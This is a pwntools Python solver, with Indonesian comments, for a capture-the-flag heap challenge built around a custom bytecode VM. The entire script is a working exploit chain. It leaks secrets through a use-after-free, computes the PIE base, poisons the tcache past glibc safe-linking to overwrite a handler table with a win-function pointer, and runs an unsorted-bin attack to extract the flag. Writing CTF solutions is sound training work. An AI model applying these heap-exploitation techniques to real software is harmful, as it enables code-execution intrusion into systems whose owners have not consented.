#!/usr/bin/env python3
from pwn import *

context.binary = elf = ELF("./chall", checksec=False)
context.log_level = "info"

LAMPIRAN_SZ = 0x20
HANDLER_MASK = 0x8B2F0F1D44C0FFEE
COOKIE_MASK = 0x71C3B00B5EEDFACE
HEAP_MASK = 0x0D15EA5ED00D1234

OP_SET_SLOT = 0x11
OP_SET_DIFF = 0x12
OP_SET_META = 0x13
OP_SET_LAMP = 0x18
OP_CREATE = 0x31
OP_EDIT = 0x32
OP_VIEW = 0x33
OP_DELETE = 0x34
OP_SUBMIT = 0x35
OP_CHECK = 0x36
OP_EXTRACT = 0x37
OP_STAMP = 0x39
OP_DROP_LAMP = 0x3A
OP_BIG_ALLOC = 0x3B
OP_HALT = 0xFF

# Offset PIE manual agar solver tetap bekerja pada binary release stripped.
OFF_HANDLER_DUMMY = 0x1870
OFF_BUKA_GERBANG = 0x2980
OFF_MEJA_HANDLER = 0x5020
OFF_TOTAL_POIN = 0x5100

class AsmNaskah:
    def __init__(self, key=0xA7):
        self.key = key
        self.buf = bytearray([key])

    def op(self, opcode):
        self.buf.append(opcode ^ self.key)
        self.key = (self.key * 0x5D + 0x17) & 0xFF

    def set_slot(self, idx):
        self.op(OP_SET_SLOT)
        self.buf += p8(idx & 0xFF)

    def set_diff(self, diff):
        self.op(OP_SET_DIFF)
        self.buf += p32(diff & 0xFFFFFFFF)

    def set_meta(self, a, b):
        self.op(OP_SET_META)
        self.buf += p64(a) + p64(b)

    def set_lamp(self, data):
        self.op(OP_SET_LAMP)
        self.buf += p16(len(data)) + data

    def create(self, idx, diff=1, lamp=None):
        self.set_slot(idx)
        self.set_diff(diff)
        if lamp is not None:
            self.set_lamp(lamp)
        self.op(OP_CREATE)

    def edit(self, idx, meta0=0, meta1=0, diff=1, lamp=None):
        self.set_slot(idx)
        self.set_meta(meta0, meta1)
        self.set_diff(diff)
        if lamp is not None:
            self.set_lamp(lamp)
        self.op(OP_EDIT)

    def delete(self, idx):
        self.set_slot(idx)
        self.op(OP_DELETE)

    def drop_lamp(self, idx):
        self.set_slot(idx)
        self.op(OP_DROP_LAMP)

    def view(self, idx):
        self.set_slot(idx)
        self.op(OP_VIEW)

    def submit(self, idx):
        self.set_slot(idx)
        self.op(OP_SUBMIT)

    def check(self):
        self.op(OP_CHECK)

    def extract(self):
        self.op(OP_EXTRACT)

    def stamp(self, data):
        self.set_lamp(data)
        self.op(OP_STAMP)

    def big_alloc(self):
        self.op(OP_BIG_ALLOC)

    def halt(self):
        self.op(OP_HALT)
        return bytes(self.buf)

def start():
    if args.REMOTE:
        host = args.HOST or "127.0.0.1"
        port = int(args.PORT or 9999)
        return remote(host, port)
    return process(elf.path, stderr=STDOUT, env={"LIBC_FATAL_STDERR_": "1"})

io = None

def run_mesin(code):
    io.sendlineafter(b"> ", b"8")
    io.sendlineafter(b"Panjang naskah: ", str(len(code)).encode())
    io.sendafter(b"Isi naskah: ", code)
    try:
        return io.recvuntil(b"Naskah selesai.", drop=False)
    except EOFError:
        leftover = io.recvall(timeout=1)
        if leftover:
            log.failure(leftover.decode(errors="replace"))
        raise

def grab_hex(blob, label):
    m = re.search(rb"%s\s*: (0x[0-9a-fA-F]+)" % re.escape(label), blob)
    if not m:
        log.failure(blob.decode(errors="replace"))
        raise ValueError(f"missing {label!r}")
    return int(m.group(1), 16)

def main():
    global io
    io = start()

    # Stage 1: grooming awal. Slot 2 sengaja disubmit lalu dihapus agar
    # rahasia hanya bocor lewat UAF struct besar/unsorted, bukan jalur normal.
    s1 = AsmNaskah()
    s1.create(0, diff=70000)
    s1.create(1, diff=1)
    s1.create(2, diff=1)
    s1.create(3, diff=1)
    s1.create(4, diff=1)
    s1.submit(2)
    s1.delete(2)
    s1.view(2)
    leak_secret = run_mesin(s1.halt())

    # Stage 2: leak tcache safe-linking dari lampiran 3/4.
    s1b = AsmNaskah()
    s1b.drop_lamp(3)
    s1b.drop_lamp(4)
    s1b.view(4)
    leak4 = run_mesin(s1b.halt())

    heap_seal_key = grab_hex(leak_secret, b"stempel arsip") ^ HEAP_MASK
    handler_cookie = grab_hex(leak_secret, b"kupon lembur") ^ COOKIE_MASK
    handler_seal = grab_hex(leak_secret, b"tiket panitia") ^ HANDLER_MASK
    chunk4_page = grab_hex(leak4, b"kode lampiran") ^ heap_seal_key
    encoded_next = grab_hex(leak4, b"inti lampiran")
    keep_fd4 = grab_hex(leak4, b"nomor revisi")
    keep_bk4 = grab_hex(leak4, b"cap panitia")
    dummy = handler_seal ^ handler_cookie
    chunk3 = encoded_next ^ chunk4_page

    exe_base = dummy - OFF_HANDLER_DUMMY
    total_poin = exe_base + OFF_TOTAL_POIN
    handler_table = exe_base + OFF_MEJA_HANDLER
    win = exe_base + OFF_BUKA_GERBANG
    sealed_win = win ^ handler_cookie

    log.info(f"PIE base         = {exe_base:#x}")
    log.info(f"total_poin       = {total_poin:#x}")
    log.info(f"handler table    = {handler_table:#x}")
    log.info(f"buka_gerbang     = {win:#x}")
    log.info(f"handler cookie   = {handler_cookie:#x}")
    log.info(f"heap seal key    = {heap_seal_key:#x}")
    log.info(f"chunk4 page      = {chunk4_page:#x}")
    log.info(f"chunk3 decoded   = {chunk3:#x}")

    # Stage 2: tcache poisoning safe-linking ke meja_handler.
    poison_target = handler_table
    poison = poison_target ^ chunk4_page
    s2a = AsmNaskah()
    s2a.edit(4, meta0=keep_fd4, meta1=keep_bk4, lamp=p64(poison))
    s2a.create(5, diff=1)
    run_mesin(s2a.halt())

    s2b = AsmNaskah()
    # glibc 2.35: masih ada satu entry tcache kecil yang perlu dikonsumsi
    # sebelum entry hasil poisoning overlap ke meja_handler.
    s2b.stamp(b"X" * LAMPIRAN_SZ)
    s2b.stamp(p64(0) + p64(0) + p64(sealed_win))
    run_mesin(s2b.halt())

    # Stage 3: leak unsorted fd dari soal besar yang sudah dihapus.
    s2c = AsmNaskah()
    s2c.delete(0)
    s2c.view(0)
    leak0 = run_mesin(s2c.halt())

    unsorted_fd = grab_hex(leak0, b"cap panitia")
    lamp0_page = grab_hex(leak0, b"kode lampiran") ^ heap_seal_key
    log.info(f"unsorted fd      = {unsorted_fd:#x}")
    log.info(f"lamp0 page       = {lamp0_page:#x}")

    # Stage 4: integer overflow staging, unsorted-bin attack ke total_poin, extract.
    s3 = AsmNaskah()
    s3.submit(0)
    s3.edit(0, meta0=unsorted_fd, meta1=total_poin - 0x10, diff=70000, lamp=p64(lamp0_page))
    s3.big_alloc()
    s3.check()
    s3.extract()
    out = run_mesin(s3.halt())

    flag = b"CTF{" + out.split(b"CTF{", 1)[1].split(b"}", 1)[0] + b"}"
    print(flag.decode(errors="replace"))

if __name__ == "__main__":
    main()
